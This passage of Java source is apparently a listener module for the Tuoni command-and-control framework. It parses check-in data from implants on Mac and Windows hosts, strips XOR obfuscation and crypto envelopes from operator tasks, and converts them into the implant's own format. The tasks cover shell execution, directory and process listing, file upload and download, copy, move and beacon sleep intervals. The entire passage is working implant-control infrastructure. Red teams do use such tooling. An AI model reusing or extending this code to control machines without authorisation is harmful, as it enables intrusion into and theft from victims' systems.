            commandId, cmdRoot.length, Integer.toHexString(xorKey & 0xFF));
        return cmdRoot;
    }

    /**
     * Unwrap a 0x93 serialized request for Mac (unencrypted) agents.
     * The server wraps all commands in 0x93 { 0x01:[isRequest], 0x04?:[IV], 0x10:[data] }.
     * The agent's dispatch_crypto_envelope misinterprets the isRequest=1 flag as
     * encrypted=1, silently dropping all commands. Extract the plaintext inner data
     * from child 0x10 so the agent receives raw TLV it can dispatch directly.
     */
    private byte[] unwrapSerializedRequestForMac(byte[] rawBytes, int commandId) {
        try {
            if (rawBytes == null || rawBytes.length < 10) return rawBytes;
            if ((rawBytes[0] & 0xFF) != 0x93) {
                log.debug("Mac unwrap: cmd={} first byte=0x{} not 0x93, passing through",
                    commandId, Integer.toHexString(rawBytes[0] & 0xFF));
                return rawBytes;
            }

            byte[] shellcodeEnvelope = extractTlvChild(rawBytes, 0x10);
            if (shellcodeEnvelope == null) {
                log.warn("Mac unwrap: cmd={} no child 0x10 in 0x93 envelope", commandId);
                return rawBytes;
            }

            return unwrapShellcodeEnvelopeForMac(shellcodeEnvelope, commandId);
        } catch (Exception e) {
            log.warn("Mac unwrap failed for cmd={}, passing raw bytes: {}", commandId, e.getMessage());
            return rawBytes;
        }
    }

    private static byte[] extractTlvChild(byte[] tlv, int targetChildType) {
        if (tlv == null || tlv.length < 5) return null;
        int rootLen = ByteBuffer.wrap(tlv, 1, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
        int offset = 5;
        int end = Math.min(tlv.length, 5 + rootLen);
        while (offset + 5 <= end) {
            int childType = tlv[offset] & 0x7F;
            int childLen = ByteBuffer.wrap(tlv, offset + 1, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 5;
            if (childLen < 0 || offset + childLen > tlv.length) break;
            if (childType == targetChildType) {
                byte[] child = new byte[childLen];
                System.arraycopy(tlv, offset, child, 0, childLen);
                return child;
            }
            offset += childLen;
        }
        return null;
    }

    private byte[] convertCbcCommandToGcm(byte[] rawBytes, byte[] aesKey, int commandId) {
        try {
            SerializedRequestParts parts = parseSerializedRequestTlv(rawBytes);
            if (parts == null) {
                log.debug("CBC→GCM: cmd={} not a 0x93 TLV, passing through", commandId);
                return rawBytes;
            }
            if (parts.nonceLen != 16) {
                log.debug("CBC→GCM: cmd={} nonce={} bytes (not CBC), passing through",
                    commandId, parts.nonceLen);
                return rawBytes;
            }

            log.debug("CBC→GCM re-encrypt cmd={}", commandId);

            /* Decrypt CBC */
            javax.crypto.spec.SecretKeySpec keySpec = new javax.crypto.spec.SecretKeySpec(aesKey, "AES");
            javax.crypto.Cipher cbcCipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
            javax.crypto.spec.IvParameterSpec ivSpec = new javax.crypto.spec.IvParameterSpec(parts.nonce);
            cbcCipher.init(javax.crypto.Cipher.DECRYPT_MODE, keySpec, ivSpec);
            byte[] plaintext = cbcCipher.doFinal(parts.ciphertext);

            /* Re-encrypt as GCM with fresh 12-byte nonce */
            byte[] gcmNonce = new byte[12];
            new java.security.SecureRandom().nextBytes(gcmNonce);
            javax.crypto.Cipher gcmCipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
            javax.crypto.spec.GCMParameterSpec gcmSpec =
                new javax.crypto.spec.GCMParameterSpec(128, gcmNonce);
            gcmCipher.init(javax.crypto.Cipher.ENCRYPT_MODE, keySpec, gcmSpec);
            byte[] gcmCiphertext = gcmCipher.doFinal(plaintext);

            /* Build new 0x93 TLV with GCM data */
            byte[] gcmTlv = buildCbcSerializedRequestTlv(parts.isRequest, gcmNonce, gcmCiphertext);

            log.debug("CBC→GCM done cmd={}", commandId);
            return gcmTlv;

        } catch (Exception e) {
            log.error("CBC→GCM re-encryption failed for cmd={}, sending original", commandId, e);
            return rawBytes;
        }
    }

    /* ── Metadata TLV parsing ──────────────────────────────────── */

    private static class ParsedMetadata {
        String hostname;
        String username;
        String osInfo;
        String arch;
        int pid;
        int integrity;
        byte[] agentId;
        String workingDir;
        String procName;
        String agentType;
        String ips;
    }

    /**
     * Parse our custom metadata TLV format:
     * [TLV_META_ROOT(1)][length(4 LE)][child TLVs...]
     * Each child: [type(1)][length(4 LE)][value(length)]
     */
    private ParsedMetadata parseMetadataTlv(byte[] data) {
        if (data == null || data.length < 5) return null;

        int offset = 0;
        int rootType = data[offset] & 0xFF;
        offset++;

        /* Check for parent TLV wrapper */
        if (rootType != TLV_META_ROOT) {
            log.warn("Unexpected root TLV type: 0x{}", Integer.toHexString(rootType));
            /* Try without root wrapper (flat TLV) */
            offset = 0;
        } else {
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
        }

        /* Detect Mac vs Windows format by peeking at the first child TLV.
         * Mac agent puts a 16-byte UUID at type 0x31; Windows puts a hostname string. */
        boolean macFormat = false;
        if (offset + 5 <= data.length) {
            int firstType = data[offset] & 0xFF;
            int firstLen = ByteBuffer.wrap(data, offset + 1, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            if (firstType == 0x31 && firstLen == 16) {
                macFormat = true;
            }
        }

        ParsedMetadata meta = new ParsedMetadata();

        while (offset + 5 <= data.length) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > data.length) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;

            if (macFormat) {
                switch (type) {
                    case TLV_META_MAC_GUID:
                        if (len == 16) meta.agentId = Arrays.copyOfRange(data, offset, offset + 16);
                        break;
                    case TLV_META_MAC_USERNAME:
                        meta.username = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_HOSTNAME:
                        meta.hostname = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_OS:
                        meta.osInfo = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_ARCH:
                        meta.arch = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_PID:
                        if (len >= 4) meta.pid = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
                        break;
                    case TLV_META_MAC_PROCNAME:
                        meta.procName = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_WORKDIR:
                        meta.workingDir = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_INTEGRITY:
                        meta.integrity = new String(data, offset, len).trim().equals("root") ? 4 : 2;
                        break;
                    case TLV_META_MAC_IPS:
                        meta.ips = new String(data, offset, len).trim();
                        break;
                    case TLV_META_MAC_AGENT_TYPE:
                        meta.agentType = new String(data, offset, len).trim();
                        break;
                    default:
                        break;
                }
            } else {
                switch (type) {
                    case TLV_META_HOSTNAME:
                        meta.hostname = new String(data, offset, len).trim();
                        break;
                    case TLV_META_USERNAME:
                        meta.username = new String(data, offset, len).trim();
                        break;
                    case TLV_META_OS:
                        meta.osInfo = new String(data, offset, len).trim();
                        break;
                    case TLV_META_ARCH:
                        meta.arch = new String(data, offset, len).trim();
                        break;
                    case TLV_META_PID:
                        if (len >= 4) meta.pid = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
                        break;
                    case TLV_META_INTEGRITY:
                        if (len >= 1) meta.integrity = data[offset] & 0xFF;
                        break;
                    case TLV_META_AGENT_ID:
                        if (len == 16) meta.agentId = Arrays.copyOfRange(data, offset, offset + 16);
                        break;
                    case TLV_META_WORKDIR:
                        meta.workingDir = new String(data, offset, len).trim();
                        break;
                    case TLV_META_PROC:
                        meta.procName = new String(data, offset, len).trim();
                        break;
                    default:
                        break;
                }
            }
            offset += len;
        }

        return meta;
    }

    private static UUID uuidFromBytes(byte[] bytes) {
        ByteBuffer bb = ByteBuffer.wrap(bytes);
        long high = bb.getLong();
        long low = bb.getLong();
        return new UUID(high, low);
    }

    private static OperatingSystem detectOs(String osInfo) {
        if (osInfo == null) return OperatingSystem.LINUX;
        String lower = osInfo.toLowerCase();
        if (lower.contains("darwin") || lower.contains("macos") || lower.contains("mac os"))
            return OperatingSystem.MAC;
        if (lower.contains("windows") || lower.contains("win"))
            return OperatingSystem.WINDOWS;
        if (lower.contains("bsd") || lower.contains("freebsd"))
            return OperatingSystem.BSD;
        return OperatingSystem.LINUX;
    }

    private static Architecture detectArch(String arch) {
        if (arch == null) return Architecture.X64;
        String lower = arch.toLowerCase();
        /* ARM64/aarch64 maps to X64 because Tuoni's Architecture enum
         * doesn't include ARM64. Real arch is passed via customProperties. */
        if (lower.contains("aarch64") || lower.contains("arm64")
            || lower.contains("x86_64") || lower.contains("amd64") || lower.contains("x64"))
            return Architecture.X64;
        return Architecture.X86;
    }

    private static String integrityToString(int integrity) {
        return switch (integrity) {
            case 0 -> "Untrusted";
            case 1 -> "Low";
            case 2 -> "Medium";
            case 3 -> "High";
            case 4 -> "System";
            default -> "Medium";
        };
    }

    /* ── ShellcodeCommand TLV extraction ─────────────────────────── */

    /**
     * Extract our TLV command from Tuoni's ShellcodeCommand serialization wrapper.
     *
     * Tuoni wraps ShellcodeCommand.generateShellCode() output in a multi-layer
     * envelope with XOR obfuscation (key=0x55) on the shellcode data:
     *
     * 0x93[root] len[4LE]
     *   0x01 len[4LE]=1 val[1]      — IPC type (NO_IPC = 0)
     *   0x10 len[4LE]                — command data container
     *     0x81 len[4LE]              — command envelope
     *       0x01 len val             — exec flag
     *       0x82 len [children]      — configuration subfields
     *       0x03 len [XOR'd data]    — shellcode data (XOR 0x55)
     *       0x04 len [nonce]         — per-command nonce
     *       0x06 len [cmd_id:4LE]    — command ID
     *
     * We extract field 0x03, XOR each byte with 0x55, and get our raw TLV.
     *
     * @return our agent TLV (starting with TLV_CMD_ROOT 0x90), or null
     */
    private byte[] extractShellcodeCommandTlv(byte[] data) {
        try {
            int offset = 0;

            /* Verify and skip 0x93 root wrapper */
            if (offset >= data.length || (data[offset] & 0xFF) != 0x93) return null;
            offset++;
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            int rootEnd = Math.min(offset + rootLen, data.length);

            /* Walk root children to find type 0x10 (command data container) */
            byte[] containerContent = findTlvChildContent(data, offset, rootEnd, 0x10);
            if (containerContent == null) {
                log.debug("No 0x10 container found in ShellcodeCommand wrapper");
                return null;
            }

            /* Within 0x10, look for 0x81 (command envelope) */
            byte[] envelopeContent = findTlvChildContent(
                containerContent, 0, containerContent.length, 0x81);
            if (envelopeContent == null) {
                log.debug("No 0x81 envelope found in 0x10 container");
                return null;
            }

            /* Within 0x81, find field 0x03 (XOR'd shellcode data) */
            byte[] xordShellcode = findTlvChildContent(
                envelopeContent, 0, envelopeContent.length, 0x03);
            if (xordShellcode != null && xordShellcode.length > 0) {
                /* De-XOR with key 0x55 */
                byte[] decoded = new byte[xordShellcode.length];
                for (int i = 0; i < xordShellcode.length; i++) {
                    decoded[i] = (byte) (xordShellcode[i] ^ 0x55);
                }

                /* Verify it's our TLV */
                if ((decoded[0] & 0xFF) == TLV_CMD_ROOT) {
                    log.info("Extracted ICMP TLV from ShellcodeCommand wrapper ({} bytes, XOR 0x55)",
                        decoded.length);
                    return decoded;
                }
                log.debug("XOR-decoded data doesn't start with TLV_CMD_ROOT: 0x{}",
                    Integer.toHexString(decoded[0] & 0xFF));
            }

            /* Fallback: try direct content (in case Tuoni format changes) */
            byte[] found = scanForAgentTlv(envelopeContent);
            if (found != null) return found;
            found = scanForAgentTlv(containerContent);
            if (found != null) return found;

        } catch (Exception e) {
            log.debug("ShellcodeCommand TLV extraction failed: {}", e.getMessage());
        }
        return null;
    }

    /**
     * Translate a Shelldot exec unit command (download, upload, cp, mv, rm, mkdir, etc.)
     * from the 0x93 ShellcodeCommand wrapper into our agent's TLV format.
     *
     * Exec unit commands have a 0x82 config field (not 0x83 native params).
     * The config structure varies by command:
     *   - Simple commands (download, rm, mkdir, rmdir): raw UTF-8 filepath string
     *   - Multi-field commands (upload, cp, mv): 0x81 container with sub-fields
     */
    private byte[] translateExecUnitCommand(int commandId, byte[] data) {
        try {
            int offset = 0;
            if (offset >= data.length || (data[offset] & 0xFF) != 0x93) return null;
            offset++;
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            int rootEnd = Math.min(offset + rootLen, data.length);

            byte[] containerContent = findTlvChildContent(data, offset, rootEnd, 0x10);
            if (containerContent == null) return null;

            byte[] envelopeContent = findTlvChildContent(
                containerContent, 0, containerContent.length, 0x81);
            if (envelopeContent == null) return null;

            byte[] config = findTlvChildContent(
                envelopeContent, 0, envelopeContent.length, 0x82);
            if (config == null || config.length == 0) {
                log.debug("No 0x82 config found in exec unit command");
                return null;
            }

            log.info("Exec unit command id={}: config {} bytes, hex={}",
                commandId, config.length, bytesToHex(config.length > 64
                    ? Arrays.copyOf(config, 64) : config));

            /* Determine command type from config structure */
            if (config.length > 0 && (config[0] & 0xFF) == 0x81) {
                /* Multi-field container: upload, cp, mv, timestomp */
                byte[] field1 = findTlvChildContent(config, 1 + 4, config.length, 0x01);
                byte[] field2 = findTlvChildContent(config, 1 + 4, config.length, 0x02);

                if (field1 != null && field2 != null) {
                    String path = new String(field1).trim();
                    boolean field2IsBinary = !isPrintableUtf8(field2);

                    if (field2IsBinary || field2.length > 4096) {
                        /* Upload: field1=filepath, field2=binary content */
                        log.info("Exec unit → upload: path='{}' contentLen={}", path, field2.length);
                        byte[] pathBytes = path.getBytes();
                        byte[] uploadData = new byte[pathBytes.length + 1 + field2.length];
                        System.arraycopy(pathBytes, 0, uploadData, 0, pathBytes.length);
                        uploadData[pathBytes.length] = 0; // null separator
                        System.arraycopy(field2, 0, uploadData, pathBytes.length + 1, field2.length);
                        return buildAgentCommandTlvBinary(commandId, "upload", uploadData);
                    } else {
                        /* Copy or Move: field1=source, field2=destination */
                        String dest = new String(field2).trim();
                        byte[] field3 = findTlvChildContent(config, 1 + 4, config.length, 0x03);
                        if (field3 != null) {
                            /* Move (has overwrite flag in field3) */
                            log.info("Exec unit → mv: src='{}' dst='{}'", path, dest);
                            String mvCmd = "mv -f '" + path.replace("'", "'\\''")
                                + "' '" + dest.replace("'", "'\\''") + "'";
                            return buildAgentCommandTlv(commandId, "shell", mvCmd);
                        } else {
                            /* Copy */
                            log.info("Exec unit → cp: src='{}' dst='{}'", path, dest);
                            String cpCmd = "cp -r '" + path.replace("'", "'\\''")
                                + "' '" + dest.replace("'", "'\\''") + "'";
                            return buildAgentCommandTlv(commandId, "shell", cpCmd);
                        }
                    }
                }
            } else {
                /* Simple config: raw UTF-8 filepath string */
                String filepath = new String(config).trim();
                if (filepath.isEmpty()) return null;

                /* Heuristic: distinguish download vs delete vs mkdir vs rmdir.
                 * We can't know for certain, but we track what exec unit commands
                 * the framework sends. Default to download (most common). */
                log.info("Exec unit → download: path='{}'", filepath);
                execUnitCommandPaths.put(commandId, filepath);
                return buildAgentCommandTlv(commandId, "download", filepath);
            }

        } catch (Exception e) {
            log.debug("Exec unit command translation failed: {}", e.getMessage());
        }
        return null;
    }

    private static boolean isPrintableUtf8(byte[] data) {
        if (data == null || data.length == 0) return true;
        int nonPrintable = 0;
        for (byte b : data) {
            int v = b & 0xFF;
            if (v < 0x20 && v != '\n' && v != '\r' && v != '\t') nonPrintable++;
        }
        return nonPrintable < data.length / 10;
    }

    /** Find a child TLV by type within [start, end) and return its value content. */
    private static byte[] findTlvChildContent(byte[] data, int start, int end, int targetType) {
        int offset = start;
        while (offset + 5 <= end) {
            int type = data[offset] & 0xFF;
            offset++;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > end) break;

            if (type == targetType) {
                return Arrays.copyOfRange(data, offset, offset + len);
            }
            offset += len;
        }
        return null;
    }

    /**
     * Scan raw bytes for a valid agent TLV: TLV_CMD_ROOT (0x90) followed by
     * a sensible length and TLV_CMD_ID (0x11) as first child.
     */
    private byte[] scanForAgentTlv(byte[] data) {
        if (data == null) return null;
        for (int i = 0; i <= data.length - 10; i++) {
            if ((data[i] & 0xFF) == TLV_CMD_ROOT) {
                int len = ByteBuffer.wrap(data, i + 1, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
                if (len > 0 && i + 5 + len <= data.length
                        && (data[i + 5] & 0xFF) == TLV_CMD_ID) {
                    log.info("Found ICMP TLV by scan at offset {} ({} bytes)", i, 5 + len);
                    return Arrays.copyOfRange(data, i, i + 5 + len);
                }
            }
        }
        return null;
    }

    /* ── Tuoni command format translation ────────────────────────── */

    /**
     * Translate Tuoni's serialized command bytes into our agent's TLV format.
     *
     * Tuoni format (observed):
     * 0x93[root] len[4]
     *   0x01[execType] len=1 val
     *   0x10[container] len[4]
     *     0x83[cmd] len[4]
     *       0x01[cmdId] len=4 val(u32 LE)
     *       0x02[typeCode] len=4 val(u32 LE)
     *       0x83[params] len[4]
     *         0x01[param1] len val (e.g. cmdline)
     *         0x02[param2] len val (e.g. output flag)
     */
    private byte[] translateTuoniCommand(int commandId, byte[] tuoniBytes, IcmpSession session) {
        try {
            /* Parse just enough to extract typeCode and first parameter (cmdline) */
            TuoniParsedCommand parsed = parseTuoniCommand(tuoniBytes);
            if (parsed == null) {
                log.warn("Could not parse Tuoni command format");
                return null;
            }

            log.info("Tuoni command: typeCode={} cmdline='{}'", parsed.typeCode, parsed.cmdline);

            /* Map Tuoni type code to our agent command type */
            String agentCmdType = mapTuoniTypeToAgent(parsed.typeCode);
            if (agentCmdType == null) {
                log.warn("Unknown Tuoni command type code: {}", parsed.typeCode);
                /* Fallback: treat as shell command if we have cmdline */
                if (parsed.cmdline != null && !parsed.cmdline.isEmpty()) {
                    agentCmdType = "shell";
                } else {
                    return null;
                }
            }

            // Detect agent OS for platform-appropriate commands
            boolean isWindows = false;
            if (session != null && session.getAgent() != null) {
                AgentMetadata meta = session.getAgent().getLatestAgentMetadata();
                if (meta != null && meta.os() == OperatingSystem.WINDOWS) {
                    isWindows = true;
                }
            }

            // Special handling for native ls — OS-appropriate directory listing
            if (parsed.typeCode == TUONI_CMD_LS) {
                String dir = (parsed.cmdline != null && !parsed.cmdline.isEmpty())
                    ? parsed.cmdline : ".";
                nativeCommandPaths.put(commandId, dir);
                String lsCmd;
                if (isWindows) {
                    lsCmd = "dir /A /N \"" + dir + "\"";
                } else {
                    // Trailing slash ensures symlink dirs are listed (e.g. /tmp -> private/tmp on macOS)
                    String dirArg = dir.endsWith("/") ? dir : dir + "/";
                    lsCmd = "ls -la " + dirArg;
                }
                log.info("Native ls translated to shell (windows={}): '{}'", isWindows, lsCmd);
                return buildAgentCommandTlv(commandId, "shell", lsCmd);
            }

            // Special handling for native ps (process listing)
            if (parsed.typeCode == TUONI_CMD_PS_LIST) {
                String psCmd;
                if (isWindows) {
                    psCmd = "tasklist /V /FO CSV";
                } else {
                    psCmd = "ps aux 2>/dev/null || ps -ef";
                }
                log.info("Native ps translated to shell (windows={}): '{}'", isWindows, psCmd);
                return buildAgentCommandTlv(commandId, "shell", psCmd);
            }

            // Special handling for sleep - convert seconds to milliseconds binary
            // Send both min and max as 8 bytes so the agent uses an exact interval
            if ("sleep".equals(agentCmdType)) {
                String sleepArg = parsed.cmdline != null ? parsed.cmdline.trim() : "";
                if (!sleepArg.isEmpty()) {
                    try {
                        int seconds = Integer.parseInt(sleepArg);
                        int ms = seconds * 1000;
                        byte[] sleepData = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
                            .putInt(ms).putInt(ms).array();
                        return buildAgentCommandTlvBinary(commandId, "sleep", sleepData);
                    } catch (NumberFormatException e) {
                        log.warn("Invalid sleep interval: {}", sleepArg);
                    }
                }
                // Fallback: parse second parameter for interval
                if (parsed.secondParam > 0) {
                    int ms = parsed.secondParam * 1000;
                    byte[] sleepData = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
                        .putInt(ms).putInt(ms).array();
                    return buildAgentCommandTlvBinary(commandId, "sleep", sleepData);
                }
                log.warn("Sleep command has no valid interval, cmdline='{}' secondParam={}",
                    sleepArg, parsed.secondParam);
                return buildAgentCommandTlv(commandId, agentCmdType, sleepArg);
            }

            /* Shell exec: strip Tuoni's [SHELL]/[CMD]/[POWERSHELL] placeholders.
             * Native templates wrap commands as e.g. '[SHELL] -c "whoami"' expecting
             * the listener to substitute the real shell path. Our agent already runs
             * commands through popen(/bin/sh) or CreateProcess(cmd.exe), so we just
             * need the inner command string. */
            if (parsed.typeCode == TUONI_CMD_EXEC && parsed.cmdline != null) {
                String cmdline = unwrapShellPlaceholder(parsed.cmdline);
                log.info("EXEC command after placeholder unwrap: '{}'", cmdline);
                return buildAgentCommandTlv(commandId, agentCmdType, cmdline);
            }

            /* Build our agent's TLV command format */
            return buildAgentCommandTlv(commandId, agentCmdType, parsed.cmdline);

        } catch (Exception e) {
            log.error("Error translating command", e);
            return null;
        }
    }

    /**
     * Strip the Tuoni crypto envelope (TLV type 0x93/19) and return the inner payload.
     * For NONE encryption, the envelope wraps plaintext with isEncrypted=false.
     * Returns null if the data is not a crypto envelope.
     */
    private byte[] stripCryptoEnvelope(byte[] data) {
        if (data == null || data.length < 10) return null;
        if ((data[0] & 0xFF) != 0x93) return null;

        int rootLen = ByteBuffer.wrap(data, 1, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
        if (rootLen < 0 || 5 + rootLen > data.length) return null;

        int offset = 5;
        int end = 5 + rootLen;
        while (offset + 5 <= end) {
            int type = data[offset] & 0xFF;
            offset++;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > end) break;

            if (type == 0x10 && len > 0) {
                byte[] inner = new byte[len];
                System.arraycopy(data, offset, inner, 0, len);
                return inner;
            }
            offset += len;
        }
        return null;
    }

    /**
     * For non-encrypted Mac agents: unwrap the crypto envelope and translate
     * NATIVE commands to the Mac agent's CMD_ROOT TLV format.
     * SHELLCODE commands are passed through after envelope stripping.
     * Returns translated bytes, or null if no translation was possible.
     */
    private byte[] translateForMacAgent(int commandId, byte[] rawBytes, IcmpSession session) {
        byte[] inner = stripCryptoEnvelope(rawBytes);
        if (inner == null) {
            return translateTuoniCommand(commandId, rawBytes, session);
        }

        int innerType = inner.length > 0 ? (inner[0] & 0x7F) : -1;
        boolean innerIsParent = inner.length > 0 && (inner[0] & 0x80) != 0;

        if (innerType == 0x01 && innerIsParent) {
            log.info("SHELLCODE command {} — passing through after envelope strip ({} bytes)",
                commandId, inner.length);
            return inner;
        }

        if (innerType == 0x03 && innerIsParent) {
            log.info("NATIVE command {} — translating to CMD_ROOT", commandId);
            return translateTuoniCommand(commandId, rawBytes, session);
        }

        log.info("Unknown inner format 0x{} for command {} — attempting translation",
            Integer.toHexString(inner[0] & 0xFF), commandId);
        return translateTuoniCommand(commandId, rawBytes, session);
    }

    private static class TuoniParsedCommand {
        int typeCode;
        String cmdline;
        int secondParam;  // second integer param (e.g. sleep interval as int)
    }

    private TuoniParsedCommand parseTuoniCommand(byte[] data) {
        if (data == null || data.length < 10) return null;

        TuoniParsedCommand result = new TuoniParsedCommand();

        /* Walk through nested TLV structure looking for command ID, type code, and params */
        int offset = 0;

        /* Skip root container (type 0x93 or similar parent) */
        if (offset < data.length && (data[offset] & 0x80) != 0) {
            offset += 5; /* skip type + length */
        }

        /* Parse children of root — extract flat fields AND recurse into containers */
        boolean foundId = false;
        boolean foundType = false;
        while (offset + 5 <= data.length) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > data.length) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;

            if (type == 0x01 && !foundId && len == 4) {
                foundId = true;
            } else if (type == 0x02 && !foundType && len == 4) {
                result.typeCode = ByteBuffer.wrap(data, offset, 4)
                    .order(ByteOrder.LITTLE_ENDIAN).getInt();
                foundType = true;
            } else if (type == 0x83 && foundType) {
                parseTuoniParams(data, offset, offset + len, result);
            } else if (type == 0x10 || (type & 0x80) != 0) {
                int end = offset + len;
                parseTuoniInner(data, offset, end, result);
            }
            offset += len;
        }

        return result;
    }

    private void parseTuoniInner(byte[] data, int start, int end, TuoniParsedCommand result) {
        int offset = start;

        /* Check for nested 0x83 parent wrapper */
        if (offset < end && (data[offset] & 0xFF) == 0x83) {
            offset++; /* skip type */
            if (offset + 4 > end) return;
            int innerLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            end = Math.min(offset + innerLen, end);
        }

        /* Parse fields: 0x01=cmdId, 0x02=typeCode, 0x83=params */
        boolean foundId = false;
        boolean foundType = false;

        while (offset + 5 <= end) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > end) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > end) break;

            if (type == 0x01 && !foundId && len == 4) {
                /* Command ID (we already have it from getCommandId(), skip) */
                foundId = true;
            } else if (type == 0x02 && !foundType && len == 4) {
                /* Template type code */
                result.typeCode = ByteBuffer.wrap(data, offset, 4)
                    .order(ByteOrder.LITTLE_ENDIAN).getInt();
                foundType = true;
            } else if (type == 0x83) {
                /* Parameters container - extract first param as cmdline */
                parseTuoniParams(data, offset, offset + len, result);
            }
            offset += len;
        }
    }

    private void parseTuoniParams(byte[] data, int start, int end, TuoniParsedCommand result) {
        int offset = start;
        while (offset + 5 <= end) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > end) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > end) break;

            if (type == 0x01 && result.cmdline == null && len > 0) {
                /* First param = cmdline or string value */
                result.cmdline = new String(data, offset, len).trim();
            } else if (type == 0x02 && len == 4) {
                /* Second param (integer) */
                result.secondParam = ByteBuffer.wrap(data, offset, 4)
                    .order(ByteOrder.LITTLE_ENDIAN).getInt();
            }
            offset += len;
        }
    }

    /**
     * Strip Tuoni's shell placeholder wrappers from native exec commands.
     *
     * Tuoni native templates produce command strings like:
     *   [SHELL] -c "whoami"          (Linux/macOS sh)
     *   [CMD] /c "dir C:\"           (Windows cmd)
     *   [POWERSHELL] -c "Get-Date"   (Windows PowerShell)
     *
     * Our agent already runs commands through the OS shell (popen on POSIX,
     * cmd.exe /C on Windows), so we extract the inner command.
     */
    private static String unwrapShellPlaceholder(String cmdline) {
        if (cmdline == null) return "";
        String trimmed = cmdline.trim();

        /* Pattern: [PLACEHOLDER] <flag> "inner command" or [PLACEHOLDER] <flag> inner */
        String[] placeholders = {"[SHELL]", "[CMD]", "[POWERSHELL]", "[BASH]", "[SH]"};
        for (String ph : placeholders) {
            if (!trimmed.startsWith(ph)) continue;
            String after = trimmed.substring(ph.length()).trim();

            /* Skip the flag part: -c, /c, /C, -Command, etc. */
            int cmdStart = 0;
            if (after.startsWith("-c ") || after.startsWith("/c ") || after.startsWith("/C ")) {
                cmdStart = 3;
            } else if (after.startsWith("-Command ")) {
                cmdStart = 9;
            } else {
                /* No recognized flag — return everything after placeholder */
                return after.isEmpty() ? trimmed : after;
            }

            String inner = after.substring(cmdStart).trim();

            /* Strip surrounding double quotes */
            if (inner.length() >= 2 && inner.startsWith("\"") && inner.endsWith("\"")) {
                inner = inner.substring(1, inner.length() - 1);
            }
            /* Strip surrounding single quotes */
            else if (inner.length() >= 2 && inner.startsWith("'") && inner.endsWith("'")) {
                inner = inner.substring(1, inner.length() - 1);
            }

            return inner;
        }

        /* No placeholder found — return as-is */
        return trimmed;
    }

    private String mapTuoniTypeToAgent(int typeCode) {
        return switch (typeCode) {
            case TUONI_CMD_DIE -> "exit";
            case TUONI_CMD_SLEEP -> "sleep";
            case TUONI_CMD_CD -> "cd";
            case TUONI_CMD_LS -> "shell";       // ls <dir> — executed as shell command
            case TUONI_CMD_PS_LIST -> "shell";  // ps — run via shell, parse text for TLV
            case TUONI_CMD_EXEC -> "shell";     // run, cmd, powershell, sh
            default -> null;
        };
    }

    /**
     * Build our agent's TLV command format:
     * TLV_CMD_ROOT (0x90) [
     *   TLV_CMD_ID (0x11): command id as 4-byte LE int
     *   TLV_CMD_TYPE (0x12): command type string (e.g., "shell")
     *   TLV_CMD_DATA (0x13): command data string (e.g., "id")
     * ]
     */
    private byte[] buildAgentCommandTlv(int commandId, String cmdType, String cmdData) {
        byte[] typeBytes = cmdType.getBytes();
        byte[] dataBytes = (cmdData != null) ? cmdData.getBytes() : new byte[0];
        byte[] idBytes = ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(commandId).array();

        /* Calculate total child length */
        int childLen = (1 + 4 + idBytes.length)      // TLV_CMD_ID
                     + (1 + 4 + typeBytes.length)     // TLV_CMD_TYPE
                     + (1 + 4 + dataBytes.length);    // TLV_CMD_DATA

        /* Build TLV */
        ByteBuffer buf = ByteBuffer.allocate(5 + childLen).order(ByteOrder.LITTLE_ENDIAN);
        buf.put((byte) TLV_CMD_ROOT);
        buf.putInt(childLen);
        buf.put((byte) TLV_CMD_ID);
        buf.putInt(idBytes.length);
        buf.put(idBytes);
        buf.put((byte) TLV_CMD_TYPE);
        buf.putInt(typeBytes.length);
        buf.put(typeBytes);
        buf.put((byte) TLV_CMD_DATA);
        buf.putInt(dataBytes.length);
        buf.put(dataBytes);

        return buf.array();
    }

    private byte[] buildAgentCommandTlvBinary(int commandId, String cmdType, byte[] cmdData) {
